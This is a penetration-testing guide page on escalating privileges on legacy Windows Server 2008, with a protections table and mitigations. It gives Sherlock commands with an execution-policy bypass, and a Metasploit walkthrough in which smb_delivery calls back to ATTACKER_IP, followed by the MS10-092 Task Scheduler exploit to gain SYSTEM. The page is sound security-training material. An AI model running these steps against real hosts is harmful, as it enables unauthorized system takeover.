[Home](../README.md) / [Windows privilege escalation](README.md) / Windows: Legacy systems

# Windows Server

| Reference | Details |
|---|---|
| **Summary** | Missing protections and known local exploits on Windows Server 2008. |
| **Impact** | Escalation from a normal user to `SYSTEM` through a missing update. |
| **Typical severity** | Critical |
| **CWE** | [CWE-1104](https://cwe.mitre.org/data/definitions/1104.html), [CWE-269](https://cwe.mitre.org/data/definitions/269.html) |
| **Tools** | Sherlock, Windows Exploit Suggester, Metasploit |
| **Remediation** | Upgrade to a supported version, or isolate the server. |
| **Practice** | 2 step-by-step tests |

**On this page:** [What it is](#what-it-is) · [Protections by version](#protections-by-version) · [Tests](#tests) · [Reading the results](#reading-the-results) · [Mitigation](#mitigation)

## What it is

Windows Server 2008 and 2008 R2 left normal support on 14 January 2020. They still appear in internal tests of large companies, either forgotten or needed by an important application.

## Protections by version

| Feature | 2008 R2 | 2012 R2 | 2016 | 2019 |
|---|---|---|---|---|
| Defender for Endpoint, built-in and improved | No | No | No | Yes |
| Just Enough Administration | Partial | Partial | Yes | Yes |
| Credential Guard | No | No | Yes | Yes |
| Remote Credential Guard | No | No | Yes | Yes |
| Device Guard | No | No | Yes | Yes |
| AppLocker | Partial | Yes | Yes | Yes |
| Windows Defender | Partial | Partial | Yes | Yes |
| Control Flow Guard | No | No | Yes | Yes |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Find missing updates with Sherlock</b></summary>

**Goal:** List known local vulnerabilities.

**Method:** Read the update level, then compare it with the checks in Sherlock.

**Steps**

1. Read the installed updates:

```cmd
wmic qfe
```

2. Load Sherlock and run all checks. The first line changes the policy only for this window:

```powershell
Set-ExecutionPolicy Bypass -Scope Process
Import-Module .\Sherlock.ps1
Find-AllVulns
```

3. Note each result with `Appears Vulnerable`, and confirm it with the build number.

</details>

<details>
<summary><b>Test 2: Prove MS10-092 in a lab</b></summary>

**Goal:** Show that a normal user can become `SYSTEM`.

**Method:** The Task Scheduler stores tasks as XML files and protected them only with a weak checksum (CRC32). The module changes a task and corrects the checksum, so the changed task runs as `SYSTEM`.

**Steps**

1. In Metasploit, create a session as the normal user. The module `smb_delivery` shares a DLL and prints a command for the target:

```
use exploit/windows/smb/smb_delivery
set SRVHOST ATTACKER_IP
set LHOST ATTACKER_IP
set target 0
run
```

2. Run the printed `rundll32.exe` command on the lab host. The number after the comma selects the function in the DLL.
3. Open the session and compare the architecture:

```
sessions -i 1
sysinfo
```

4. If `Architecture` is `x64` and `Meterpreter` is `x86`, find a 64-bit process of the same user and move to it:

```
ps
migrate PID
background
```

5. Load the module and set the session:

```
use exploit/windows/local/ms10_092_schelevator
set SESSION 1
set LHOST ATTACKER_IP
set LPORT 4443
run
```

6. Confirm the result with `getuid`. It should show `NT AUTHORITY\SYSTEM`.
7. Check that the module deleted its task and file.

</details>

## Reading the results

| Message | Meaning |
|---|---|
| `Appears Vulnerable` | A candidate, not proof |
| `Not supported on 64-bit systems` | This exploit does not fit the host |
| `Exploit completed, but no session was created` after `smb_delivery` | Normal. The module waits for the command on the target |
| `Running against via WOW64 is not supported` | The session is 32-bit on a 64-bit system. Do step 4 |
| `The target is not exploitable` | The automatic check failed. In a lab, `set ForceExploit true` skips it. On a client system, stop here |

## Mitigation

- Ask about business needs before you recommend turning the server off.
- Upgrade, or separate the server and buy extended support.
- Install all updates that are available for the version.

---

Previous: [Legacy operating systems](29-legacy-systems.md) | Next: [Windows desktop versions](31-windows-desktop.md)
